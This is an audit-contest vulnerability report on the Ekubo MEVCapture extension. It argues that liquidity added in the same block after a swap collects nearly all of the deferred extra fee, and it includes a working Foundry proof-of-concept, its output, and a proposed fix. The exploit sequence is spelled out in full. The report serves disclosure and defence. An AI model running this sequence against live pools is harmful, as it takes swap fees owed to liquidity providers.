<!-- box: Title -->

# MEVCapture defers the extra swap fee, so liquidity added after the swap collects it

<!-- box: Asset / component -->
**Asset / component:** `MEVCapture` extension, `src/extensions/MEVCapture.sol:97-125` and `:177-256`, with `Core.accumulateAsFees` in `src/Core.sol:228-268` (code-423n4/2025-11-ekubo)

<!-- box: Severity claimed -->
**Severity claimed:** Medium. Liquidity providers who took a swap lose the extra fee it paid to an outsider who joins afterwards, which is value leaked through an attack path with one stated assumption (the attacker's transaction lands after the swap in the same block).

<!-- box: Impact category -->
**Impact category:** Theft of unclaimed yield (swap fees owed to liquidity providers)

<!-- box: Summary -->
## Summary
`MEVCapture.handleForwardData` parks its extra swap fee in Core's saved balances; only the first pool interaction of a later block pays it out, pro rata to the liquidity in range at that moment. `beforeUpdatePosition` skips that payout for the rest of the swap's block, so a narrow position opened right after a swap takes almost all of a fee it never earned.

<!-- box: Vulnerability details -->
## Vulnerability details
The extra fee goes into the extension's saved balance, not the fee accumulator:

```solidity
// src/extensions/MEVCapture.sol:244-256
                    } else if (balanceUpdate.delta1() < 0) {
                        uint128 outputAmount = uint128(uint256(-int256(balanceUpdate.delta1())));
                        int128 fee = SafeCastLib.toInt128(computeFee(outputAmount, additionalFee));

                        saveDelta1 += fee;   // <- fee is parked, not paid to the LPs that took this swap
                        balanceUpdate = createPoolBalanceUpdate(balanceUpdate.delta0(), balanceUpdate.delta1() + fee);
                    }
                ...
            if (saveDelta0 != 0 || saveDelta1 != 0) {
                CORE.updateSavedBalances(poolKey.token0, poolKey.token1, PoolId.unwrap(poolId), saveDelta0, saveDelta1);
            }
```

The hook meant to keep new liquidity out of those fees does nothing in the swap's block, because the swap already set `lastUpdateTime` to `block.timestamp` (`MEVCapture.sol:203-206`):

```solidity
// src/extensions/MEVCapture.sol:96-110
    /// Prevents new liquidity from collecting on fees
    function beforeUpdatePosition(Locker, PoolKey memory poolKey, PositionId, int128)
    ...
        accumulatePoolFees(poolKey);
    ...
    function accumulatePoolFees(PoolKey memory poolKey) public {
        ...
        if (state.lastUpdateTime() != uint32(block.timestamp)) {   // <- false for the rest of the swap's block
```

In the next block, `locked_6416899205` (`MEVCapture.sol:136-139`) calls `CORE.accumulateAsFees`, which divides the amount by the pool's current liquidity (`Core.sol:247`, `:265`).

<!-- box: Impact -->
## Impact
Liquidity providers in range for a swap lose the extra fee it paid. Any account can take it by adding a concentrated position around the post-swap tick later in the same block, then touching the pool in any later block.

In the test a swapper sells `1e22` token0 against one wide honest LP; MEVCapture saves `566854884812542443040` token1. Without the attacker the honest LP collects `566854884812542443038`. With the attacker, the attacker collects `558147938337851260482` and the honest LP `8706946474691182556`:

- attacker share: 558147938337851260482 / 566854884812542443038 = 98.46%
- honest LP share: 8706946474691182556 / 566854884812542443038 = 1.54%
- 558147938337851260482 + 8706946474691182556 = 566854884812542443038, the honest LP's whole fee without the attacker.

The attacker exits one block later with `558147938337851260481` more token1 and 1 wei less token0. Every MEVCapture pool where a swap moves the tick is exposed.

<!-- box: Proof of concept -->
## Proof of concept
1. Block 2: a swapper sells `1e22` token0 through `MEVCaptureRouter`; the extra fee is saved.
2. Still block 2: the attacker mints a 300-tick position around the new tick.
3. Block 3: the attacker's `collectFees` triggers the payout to current liquidity; it then withdraws, and the honest LP collects the rest.
4. A control run without steps 2-3 gives the honest LP's fee alone.

Mocks: the two tokens are solady `MockERC20` contracts standing in for standard ERC20s, the only kind the README supports. `vm.etch` places the real extension code at addresses whose top byte encodes their call points, as forge-std `deployCodeTo` does; this stands in for the mined deployment address that `Core.registerExtension` requires (`Core.sol:50-53`, `types/callPoints.sol:53-54`).

Save both files in `test/poc/mevcapture/`. `PoCBase.sol`:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../../lib/solady/test/utils/mocks/MockERC20.sol";

import {Core} from "../../../src/Core.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {Positions} from "../../../src/Positions.sol";
import {Orders} from "../../../src/Orders.sol";
import {MEVCaptureRouter} from "../../../src/MEVCaptureRouter.sol";
import {Router} from "../../../src/Router.sol";
import {MEVCapture} from "../../../src/extensions/MEVCapture.sol";
import {TWAMM} from "../../../src/extensions/TWAMM.sol";
import {Oracle} from "../../../src/extensions/Oracle.sol";
import {ITWAMM} from "../../../src/interfaces/extensions/ITWAMM.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {
    PoolConfig, createConcentratedPoolConfig, createFullRangePoolConfig
} from "../../../src/types/poolConfig.sol";

/// Shared deployment for the PoC. Only real protocol contracts are used; the two ERC20s are
/// plain solady MockERC20 tokens (standard ERC20, not an in-scope implementation).
abstract contract PoCBase is Test {
    Core core;
    Positions positions;
    Orders orders;
    MEVCaptureRouter router;
    MEVCapture mev;
    TWAMM twamm;
    Oracle oracle;
    MockERC20 tA;
    MockERC20 tB;
    address token0;
    address token1;

    // 0.3% fee as 0.64 fixed point
    uint64 constant FEE_30BPS = uint64((uint256(1) << 64) * 3 / 1000);

    function setUp() public virtual {
        vm.warp(1 << 20);
        core = new Core();
        // extension addresses must encode their call points in the top byte
        address mevAddr = address(uint160(0x55) << 152 | uint160(0xF00D));
        _deployAt(abi.encodePacked(type(MEVCapture).creationCode, abi.encode(core)), mevAddr);
        mev = MEVCapture(mevAddr);
        address twammAddr = address(uint160(0xD4) << 152 | uint160(0xF00D));
        _deployAt(abi.encodePacked(type(TWAMM).creationCode, abi.encode(core)), twammAddr);
        twamm = TWAMM(twammAddr);
        address oracleAddr = address(uint160(0x51) << 152 | uint160(0xF00D));
        _deployAt(abi.encodePacked(type(Oracle).creationCode, abi.encode(core)), oracleAddr);
        oracle = Oracle(oracleAddr);

        positions = new Positions(ICore(payable(address(core))), address(this), 0, 0);
        orders = new Orders(ICore(payable(address(core))), ITWAMM(address(twamm)), address(this));
        router = new MEVCaptureRouter(ICore(payable(address(core))), address(mev));

        tA = new MockERC20("A", "A", 18);
        tB = new MockERC20("B", "B", 18);
        (token0, token1) = address(tA) < address(tB) ? (address(tA), address(tB)) : (address(tB), address(tA));
    }

    /// same mechanics as forge-std deployCodeTo: run the constructor AT `where` so that
    /// Core.registerExtension sees the call-point-encoded address as msg.sender
    function _deployAt(bytes memory initCode, address where) internal {
        vm.etch(where, initCode);
        (bool ok, bytes memory runtime) = where.call("");
        require(ok, "constructor failed");
        vm.etch(where, runtime);
    }

    function fund(address who, uint256 amt) internal {
        MockERC20(token0).mint(who, amt);
        MockERC20(token1).mint(who, amt);
        vm.startPrank(who);
        MockERC20(token0).approve(address(positions), type(uint256).max);
        MockERC20(token1).approve(address(positions), type(uint256).max);
        MockERC20(token0).approve(address(router), type(uint256).max);
        MockERC20(token1).approve(address(router), type(uint256).max);
        MockERC20(token0).approve(address(orders), type(uint256).max);
        MockERC20(token1).approve(address(orders), type(uint256).max);
        vm.stopPrank();
    }

    function bal0(address who) internal view returns (uint256) {
        return MockERC20(token0).balanceOf(who);
    }

    function bal1(address who) internal view returns (uint256) {
        return MockERC20(token1).balanceOf(who);
    }

    function mevPoolKey(uint32 spacing) internal view returns (PoolKey memory) {
        return PoolKey({token0: token0, token1: token1, config: createConcentratedPoolConfig(FEE_30BPS, spacing, address(mev))});
    }

    function twammPoolKey() internal view returns (PoolKey memory) {
        return PoolKey({token0: token0, token1: token1, config: createFullRangePoolConfig(FEE_30BPS, address(twamm))});
    }
}
```

`MEVCaptureFeeTiming.t.sol`:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {PoCBase} from "./PoCBase.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {PositionId, createPositionId} from "../../../src/types/positionId.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {PoolId} from "../../../src/types/poolId.sol";
import {console2} from "forge-std/console2.sol";

contract MEVCaptureFeeTimingTest is PoCBase {
    using CoreLib for ICore;

    address honest = makeAddr("honestLP");
    address victim = makeAddr("swapper");
    address attacker = makeAddr("attacker");

    function _mevScenario(bool withAttacker)
        internal
        returns (uint256 honestFees1, uint256 attackerFees1, uint256 attackerProfit0, uint256 attackerProfit1, uint256 savedMevFee1)
    {
        PoolKey memory pk = mevPoolKey(100);
        fund(honest, 1e30);
        fund(victim, 1e30);
        fund(attacker, 1e30);

        positions.maybeInitializePool(pk, 0);

        vm.prank(honest);
        (uint256 honestId,,,) = positions.mintAndDeposit(pk, -200000, 200000, 1e24, 1e24, 0);

        // ---- block N: victim swaps token0 in (price goes down), MEVCapture charges the extra fee
        uint256 t = 1 << 20; // via_ir may cache block.timestamp inside one call frame, so track time explicitly
        vm.roll(2);
        vm.warp(t + 12);
        vm.prank(victim);
        router.swap(pk, false, int128(1e22), SqrtRatio.wrap(0), 0, type(int256).min);

        (uint128 s0, uint128 s1) = ICore(payable(address(core))).savedBalances(address(mev), token0, token1, PoolId_unwrap(pk));
        savedMevFee1 = s1; // fee is taken in the output token (token1)
        int32 tickAfter = ICore(payable(address(core))).poolState(pk.toPoolId()).tick();
        console2.log("saved MEV fee token0/token1:", s0, s1);
        console2.log("tick after swap:", tickAfter);

        uint256 a0Before = bal0(attacker);
        uint256 a1Before = bal1(attacker);
        uint256 attackerId;
        int32 lo = (tickAfter / 100) * 100 - 100;
        int32 hi = lo + 300;
        if (withAttacker) {
            // ---- still block N, AFTER the swap: attacker adds a narrow position around the current tick
            vm.prank(attacker);
            (attackerId,,,) = positions.mintAndDeposit(pk, lo, hi, 1e23, 1e23, 0);
        }

        // ---- block N+1: first interaction accumulates the saved MEV fee to in-range liquidity
        vm.roll(3);
        vm.warp(t + 24);
        if (withAttacker) {
            vm.startPrank(attacker);
            (, uint128 af1) = positions.collectFees(attackerId, pk, lo, hi);
            attackerFees1 = af1;
            // remove the liquidity again
            (, , uint128 liq) = _liquidity(pk, attackerId, lo, hi);
            positions.withdraw(attackerId, pk, lo, hi, liq);
            vm.stopPrank();
            attackerProfit0 = bal0(attacker) + 2 >= a0Before ? bal0(attacker) + 2 - a0Before : 0;
            attackerProfit1 = bal1(attacker) >= a1Before ? bal1(attacker) - a1Before : 0;
        } else {
            mev.accumulatePoolFees(pk);
        }

        vm.prank(honest);
        (, uint128 hf1) = positions.collectFees(honestId, pk, -200000, 200000);
        honestFees1 = hf1;
    }

    function PoolId_unwrap(PoolKey memory pk) internal pure returns (bytes32) {
        return PoolId.unwrap(pk.toPoolId()); // saved balances salt used by MEVCapture is the poolId
    }

    function _liquidity(PoolKey memory pk, uint256 id, int32 lo, int32 hi)
        internal
        view
        returns (uint128, uint128, uint128 liq)
    {
        PositionId pid = createPositionId(bytes24(uint192(id)), lo, hi);
        liq = ICore(payable(address(core))).poolPositions(pk.toPoolId(), address(positions), pid).liquidity;
    }

    function test_mevFeeGoesToLiquidityAddedAfterSwap() public {
        uint256 snap = vm.snapshotState();
        (uint256 honestControl,,,,) = _mevScenario(false);
        vm.revertToState(snap);
        (uint256 honestAttacked, uint256 attackerFees, uint256 p0, uint256 p1,) = _mevScenario(true);

        console2.log("honest LP token1 fees, no attacker:   ", honestControl);
        console2.log("honest LP token1 fees, with attacker: ", honestAttacked);
        console2.log("attacker token1 fees:                 ", attackerFees);
        console2.log("attacker net token0/token1 after exit:", p0, p1);

        // the attacker was not in range during the swap but takes the large majority of the MEV fee
        assertGt(attackerFees, honestControl * 8 / 10, "attacker takes >80% of the MEV fee");
        // the LP that provided the liquidity for the swap loses most of its MEV fee income
        assertLt(honestAttacked, honestControl / 5, "honest LP keeps <20% of its fee");
        // the attacker ends with more token1 than it started with
        assertGt(p1, 0, "attacker profit");
    }
}
```

Run from the repository root:

```
forge test --match-path 'test/poc/mevcapture/MEVCaptureFeeTiming.t.sol' --match-test 'test_mevFeeGoesToLiquidityAddedAfterSwap' -vv
```

Output (control run, then attack run):

```
Ran 1 test for test/poc/mevcapture/MEVCaptureFeeTiming.t.sol:MEVCaptureFeeTimingTest
[PASS] test_mevFeeGoesToLiquidityAddedAfterSwap() (gas: 4843876)
Logs:
  saved MEV fee token0/token1: 0 566854884812542443040
  tick after swap: -1897
  saved MEV fee token0/token1: 0 566854884812542443040
  tick after swap: -1897
  honest LP token1 fees, no attacker:    566854884812542443038
  honest LP token1 fees, with attacker:  8706946474691182556
  attacker token1 fees:                  558147938337851260482
  attacker net token0/token1 after exit: 1 558147938337851260481

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 6.23ms (3.55ms CPU time)

Ran 1 test suite in 8.16ms (6.23ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

`p0` is `bal0 + 2 - before`, so the logged `1` means the attacker ended 1 wei of token0 down.

<!-- box: Recommended fix -->
## Recommended fix
Credit the fee inside the swap. `accumulateAsFees` charges the lock the same debt as saving (`Core.sol:272-273`). Untested.

```diff
@@ src/extensions/MEVCapture.sol @@
                         int128 fee = SafeCastLib.toInt128(amountBeforeFee(inputAmount, additionalFee) - inputAmount);
 
-                        saveDelta0 += fee;
+                        CORE.accumulateAsFees(poolKey, uint128(fee), 0);
                         balanceUpdate = createPoolBalanceUpdate(balanceUpdate.delta0() + fee, balanceUpdate.delta1());
                     } else if (balanceUpdate.delta1() > 0) {
                         ...
-                        saveDelta1 += fee;
+                        CORE.accumulateAsFees(poolKey, 0, uint128(fee));
                         balanceUpdate = createPoolBalanceUpdate(balanceUpdate.delta0(), balanceUpdate.delta1() + fee);
                     }
                 } else {
                     if (balanceUpdate.delta0() < 0) {
                         ...
-                        saveDelta0 += fee;
+                        CORE.accumulateAsFees(poolKey, uint128(fee), 0);
                         balanceUpdate = createPoolBalanceUpdate(balanceUpdate.delta0() + fee, balanceUpdate.delta1());
                     } else if (balanceUpdate.delta1() < 0) {
                         ...
-                        saveDelta1 += fee;
+                        CORE.accumulateAsFees(poolKey, 0, uint128(fee));
                         balanceUpdate = createPoolBalanceUpdate(balanceUpdate.delta0(), balanceUpdate.delta1() + fee);
```

The block-start payout at `MEVCapture.sol:191-207` stays for balances saved earlier.

<!-- box: References -->
## References
- https://github.com/code-423n4/2025-11-ekubo/blob/main/src/extensions/MEVCapture.sol#L96-L125
- https://github.com/code-423n4/2025-11-ekubo/blob/main/src/extensions/MEVCapture.sol#L177-L256
- https://github.com/code-423n4/2025-11-ekubo/blob/main/src/Core.sol#L228-L273
